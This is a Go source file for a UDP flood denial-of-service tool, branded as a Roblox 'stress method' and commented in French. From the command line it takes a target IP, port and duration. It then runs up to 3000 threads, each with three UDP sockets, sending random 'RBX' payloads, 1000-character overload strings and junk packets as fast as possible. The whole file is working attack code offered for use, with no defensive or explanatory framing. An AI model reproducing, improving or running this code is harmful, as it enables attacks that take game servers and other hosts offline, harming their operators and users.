package main

import (
	"crypto/rand"
	"fmt"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

// Payload Roblox spécifique avec données aléatoires
func generateRobloxPayload() []byte {
	payload := make([]byte, 73) // "RBX" + 70 bytes aléatoires
	copy(payload[:3], []byte("RBX"))
	rand.Read(payload[3:])
	return payload
}

// Messages de surcharge Roblox (1000 caractères chacun)
var robloxOverloadMessages = []string{
	strings.Repeat("ROBLOX", 166) + "XX", // 1000 caractères
	strings.Repeat("GAME", 250),           // 1000 caractères
	strings.Repeat("PLAYER", 166) + "XX", // 1000 caractères
	strings.Repeat("WORLD", 200),          // 1000 caractères
	strings.Repeat("BUILD", 200),          // 1000 caractères
	strings.Repeat("SCRIPT", 166) + "XX", // 1000 caractères
	strings.Repeat("AVATAR", 166) + "XX", // 1000 caractères
	strings.Repeat("MONEY", 200),          // 1000 caractères
	strings.Repeat("LEVEL", 200),          // 1000 caractères
	strings.Repeat("SKILL", 200),          // 1000 caractères
}

// Statistiques globales
type RobloxStats struct {
	mu            sync.Mutex
	totalPackets  int64
	startTime     time.Time
}

func (s *RobloxStats) increment(count int64) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.totalPackets += count
}

func (s *RobloxStats) getStats() (int64, float64) {
	s.mu.Lock()
	defer s.mu.Unlock()
	elapsed := time.Since(s.startTime).Seconds()
	rate := float64(s.totalPackets) / elapsed
	return s.totalPackets, rate
}

// Fonction d'attaque pour un thread Roblox
func robloxAttackThread(threadID int, target string, port int, duration int, pps int, stats *RobloxStats, wg *sync.WaitGroup) {
	defer wg.Done()

	// Créer une connexion UDP
	addr := fmt.Sprintf("%s:%d", target, port)
	conn, err := net.Dial("udp", addr)
	if err != nil {
		fmt.Printf("❌ Thread %d: Erreur connexion UDP: %v\n", threadID, err)
		return
	}
	defer conn.Close()

	// OPTIMISATION EXTREME: Connexions multiples pour plus de paquets
	conn2, err2 := net.Dial("udp", addr)
	if err2 == nil {
		defer conn2.Close()
	}
	
	conn3, err3 := net.Dial("udp", addr)
	if err3 == nil {
		defer conn3.Close()
	}

	fmt.Printf("[🎮] Thread Roblox %d démarré\n", threadID)

	endTime := time.Now().Add(time.Duration(duration) * time.Second)
	threadPackets := int64(0)
	startTime := time.Now()

	// OPTIMISATION ULTRA: Multiplicateur PPS pour plus de puissance
	ppsMultiplier := 300  // 300x plus de paquets par seconde ! (ULTRA-EXTREME !)
	packetsPerCycle := pps * ppsMultiplier / 3  // Divisé par 3 pour encore plus !

	// Boucle d'attaque ULTRA-OPTIMISÉE ROBLOX
	for time.Now().Before(endTime) {
		// Envoi du payload principal Roblox - OPTIMISÉ
		for i := 0; i < packetsPerCycle; i++ {
			robloxPayload := generateRobloxPayload()
			
			// Connexion principale
			_, err := conn.Write(robloxPayload)
			if err == nil {
				threadPackets++
				stats.increment(1)
			}
			
			// OPTIMISATION EXTREME: Connexions multiples
			if err2 == nil {
				conn2.Write(robloxPayload)
				threadPackets++
				stats.increment(1)
			}
			
			if err3 == nil {
				conn3.Write(robloxPayload)
				threadPackets++
				stats.increment(1)
			}
			
			// Log détaillé des paquets Roblox
			if threadPackets%1000 == 0 {
				fmt.Printf("[🎮] Thread %d: Paquet Roblox #%d envoyé | Taille: %d bytes\n", 
					threadID, threadPackets, len(robloxPayload))
			}

			// Envoi des messages de surcharge Roblox - OPTIMISÉ AVEC CONNEXIONS MULTIPLES
			for msgIndex, msg := range robloxOverloadMessages {
				// Connexion principale
				conn.Write([]byte(msg))
				threadPackets++
				stats.increment(1)
				
				// Connexions multiples
				if err2 == nil {
					conn2.Write([]byte(msg))
					threadPackets++
					stats.increment(1)
				}
				
				if err3 == nil {
					conn3.Write([]byte(msg))
					threadPackets++
					stats.increment(1)
				}
				
				// Log des messages de surcharge
				if threadPackets%2000 == 0 {
					fmt.Printf("[💥] Thread %d: Message surcharge Roblox %d envoyé | Taille: %d bytes | Total: %d\n", 
						threadID, msgIndex+1, len(msg), threadPackets)
				}

				// Envoi de paquets aléatoires pour surcharge - OPTIMISÉ AVEC CONNEXIONS MULTIPLES
				randomPayload := make([]byte, 800)
				for j := range randomPayload {
					randomPayload[j] = byte(threadID + j + i)
				}
				
				// Connexion principale
				conn.Write(randomPayload)
				threadPackets++
				stats.increment(1)
				
				// Connexions multiples
				if err2 == nil {
					conn2.Write(randomPayload)
					threadPackets++
					stats.increment(1)
				}
				
				if err3 == nil {
					conn3.Write(randomPayload)
					threadPackets++
					stats.increment(1)
				}
				
				// Log des paquets aléatoires
				if threadPackets%3000 == 0 {
					fmt.Printf("[🎲] Thread %d: Paquet aléatoire Roblox envoyé | Taille: %d bytes | Total: %d\n", 
						threadID, len(randomPayload), threadPackets)
				}
			}
		}

		// Log des statistiques du thread
		if threadPackets%5000 == 0 {
			elapsed := time.Since(startTime).Seconds()
			rate := float64(threadPackets) / elapsed
			fmt.Printf("[📊] Thread %d: %d paquets | Taux: %.1f pkt/s | Temps écoulé: %.1fs\n", 
				threadID, threadPackets, rate, elapsed)
		}
		
		// Log détaillé des paquets envoyés (tous les 1000 paquets)
		if threadPackets%1000 == 0 {
			fmt.Printf("[🚀] Thread %d: PROGRESSION - %d paquets envoyés | Durée restante: %.1fs\n", 
				threadID, threadPackets, time.Until(endTime).Seconds())
		}

		// OPTIMISATION ULTRA: Délai ultra-court pour maximum de paquets
		time.Sleep(time.Nanosecond * 50)  // 50 nanosecondes pour ULTRA-EXTREME !
		
		// OPTIMISATION EXTREME: Envoi en batch pour plus de paquets
		if threadPackets%10000 == 0 {
			// Envoi massif de paquets supplémentaires AVEC CONNEXIONS MULTIPLES
			for batch := 0; batch < 2000; batch++ { // 2000 au lieu de 1000 !
				robloxPayload := generateRobloxPayload()
				
				// Connexion principale
				conn.Write(robloxPayload)
				threadPackets++
				stats.increment(1)
				
				// Connexions multiples
				if err2 == nil {
					conn2.Write(robloxPayload)
					threadPackets++
					stats.increment(1)
				}
				
				if err3 == nil {
					conn3.Write(robloxPayload)
					threadPackets++
					stats.increment(1)
				}
			}
		}
	}

	fmt.Printf("[✅] Thread Roblox %d terminé - %d paquets envoyés\n", threadID, threadPackets)
}

// Fonction principale d'attaque Roblox
func robloxAttack(target string, port int, duration int, threads int, pps int) {
	fmt.Printf("[🔥] ROBOX UDP FLOOD - Target: %s:%d\n", target, port)
	fmt.Printf("[⏰] Durée: %d secondes\n", duration)
	fmt.Printf("[🧵] Threads: %d\n", threads)
	fmt.Printf("[📦] PPS: %d\n", pps)
	fmt.Printf("[🕐] Démarrage: %s\n", time.Now().Format("15:04:05"))
	
	// Informations détaillées sur les paquets
	fmt.Printf("[📦] PAYLOAD ROBOX: 73 bytes (RBX + 70 bytes aléatoires)\n")
	fmt.Printf("[💥] MESSAGES SURCHARGE: %d types Roblox (1000 chars chacun)\n", len(robloxOverloadMessages))
	fmt.Printf("[🎲] PAQUETS ALÉATOIRES: 800 bytes par paquet\n")
	fmt.Printf("[📊] TOTAL PPS THÉORIQUE: %d paquets/seconde\n", pps*threads)
	fmt.Printf("[🚀] OPTIMISATION ULTRA: 300x multiplicateur PPS activé !\n")
	fmt.Printf("[🔥] PUISSANCE MAXIMALE: %d paquets/seconde théoriques !\n", pps*threads*300)
	fmt.Printf("[💥] OPTIMISATION EXTREME: Envoi en batch + délais 50ns + connexions multiples !\n")
	fmt.Printf("%s\n", strings.Repeat("=", 60))

	stats := &RobloxStats{startTime: time.Now()}
	var wg sync.WaitGroup

	// Démarrer tous les threads
	for i := 1; i <= threads; i++ {
		wg.Add(1)
		go robloxAttackThread(i, target, port, duration, pps, stats, &wg)
	}
	
	// Goroutine pour afficher les statistiques en temps réel
	go func() {
		ticker := time.NewTicker(500 * time.Millisecond)  // Toutes les 500ms pour ULTRA-EXTREME !
		defer ticker.Stop()
		
		for {
			select {
			case <-ticker.C:
				totalPackets, currentRate := stats.getStats()
				elapsed := time.Since(stats.startTime).Seconds()
				remaining := float64(duration) - elapsed
				
				if remaining > 0 {
					fmt.Printf("[📊] STATS GLOBALES ROBOX: %d paquets | %.1f pkt/s | Restant: %.1fs\n", 
						totalPackets, currentRate, remaining)
				}
			}
		}
	}()

	// Attendre la fin de tous les threads
	wg.Wait()

	// Statistiques finales
	totalPackets, finalRate := stats.getStats()
	totalTime := time.Since(stats.startTime).Seconds()

	fmt.Printf("\n[🎯] ROBOX ATTACK TERMINÉ\n")
	fmt.Printf("[📊] Total paquets envoyés: %d\n", totalPackets)
	fmt.Printf("[⏰] Temps total: %.1f secondes\n", totalTime)
	fmt.Printf("[🚀] Taux moyen: %.1f paquets/seconde\n", finalRate)
	fmt.Printf("[🕐] Fin: %s\n", time.Now().Format("15:04:05"))
}

// Fonction pour afficher l'aide
func showHelp() {
	fmt.Println("[🎮] ROBOX UDP STRESS METHOD - VERSION ULTRA-EXTREME OPTIMISÉE")
	fmt.Println(strings.Repeat("=", 50))
	fmt.Println("Usage: ./udp_roblox <ip> <port> <duration> [threads] [pps]")
	fmt.Println("Exemple: ./udp_roblox 192.168.1.1 80 60 150 750000")
	fmt.Println("")
	fmt.Println("Paramètres:")
	fmt.Println("  ip        - Adresse IP cible")
	fmt.Println("  port      - Port cible (1-65535)")
	fmt.Println("  duration  - Durée en secondes")
	fmt.Println("  threads   - Nombre de threads (défaut: 150)")
	fmt.Println("  pps       - Paquets par seconde (défaut: 750,000)")
	fmt.Println("")
	fmt.Println("Méthodes incluses:")
	fmt.Println("  - Payload Roblox spécifique (RBX + 70 bytes aléatoires)")
	fmt.Println("  - Messages de surcharge Roblox (10 types x1000 chars)")
	fmt.Println("  - Paquets aléatoires (800 bytes)")
	fmt.Println("  - Multi-threading ULTRA-EXTREME (150 threads par défaut)")
	fmt.Println("  - PPS ULTRA-EXTREME (750,000 par défaut)")
	fmt.Println("  - Multiplicateur 300x PPS activé")
	fmt.Println("  - Délais 50 nanosecondes (ULTRA-EXTREME)")
	fmt.Println("  - Envoi en batch massif (2000 paquets supplémentaires)")
	fmt.Println("  - Connexions multiples (3 connexions par thread)")
	fmt.Println("  - Statistiques en temps réel (500ms)")
	fmt.Println("  - Logs détaillés des paquets envoyés")
	fmt.Println("  - OPTIMISATION ULTRA-EXTREME pour MAXIMUM de paquets !")
}

func main() {
	args := os.Args[1:]

	// Vérifier les arguments
	if len(args) < 3 {
		showHelp()
		os.Exit(1)
	}

	// Parser les arguments
	target := args[0]
	
	port, err := strconv.Atoi(args[1])
	if err != nil || port < 1 || port > 65535 {
		fmt.Printf("❌ Port invalide: %s (doit être entre 1 et 65535)\n", args[1])
		os.Exit(1)
	}

	duration, err := strconv.Atoi(args[2])
	if err != nil || duration < 1 {
		fmt.Printf("❌ Durée invalide: %s (doit être > 0)\n", args[2])
		os.Exit(1)
	}

	// Valeurs par défaut ULTRA-EXTREME
	threads := 150  // 150 threads par défaut !
	pps := 750000   // 750,000 PPS par défaut !

	// Parser les arguments optionnels
	if len(args) > 3 {
		if t, err := strconv.Atoi(args[3]); err == nil && t > 0 {
			threads = t
		}
	}

	if len(args) > 4 {
		if p, err := strconv.Atoi(args[4]); err == nil && p > 0 {
			pps = p
		}
	}

	// Validation finale
	if threads > 3000 {  // 3000 threads maximum !
		fmt.Println("⚠️  Nombre de threads trop élevé, limité à 3000")
		threads = 3000
	}

	if pps > 100000000 {  // 100 millions de PPS maximum !
		fmt.Println("⚠️  PPS trop élevé, limité à 100,000,000")
		pps = 100000000
	}

	// Démarrer l'attaque
	fmt.Println("[🎮] ROBOX UDP STRESS METHOD - VERSION ULTRA-EXTREME OPTIMISÉE")
	fmt.Println(strings.Repeat("=", 50))

	// Test de connexion initial
	fmt.Printf("[🔍] Test de connexion vers %s:%d...\n", target, port)
	testConn, err := net.DialTimeout("udp", fmt.Sprintf("%s:%d", target, port), 5*time.Second)
	if err != nil {
		fmt.Printf("[⚠️] Impossible de se connecter à %s:%d - %v\n", target, port, err)
		fmt.Println("[💡] L'attaque continuera mais pourrait échouer")
	} else {
		testConn.Close()
		fmt.Printf("[✅] Connexion test réussie vers %s:%d\n", target, port)
	}

	// Démarrer l'attaque
	robloxAttack(target, port, duration, threads, pps)
}
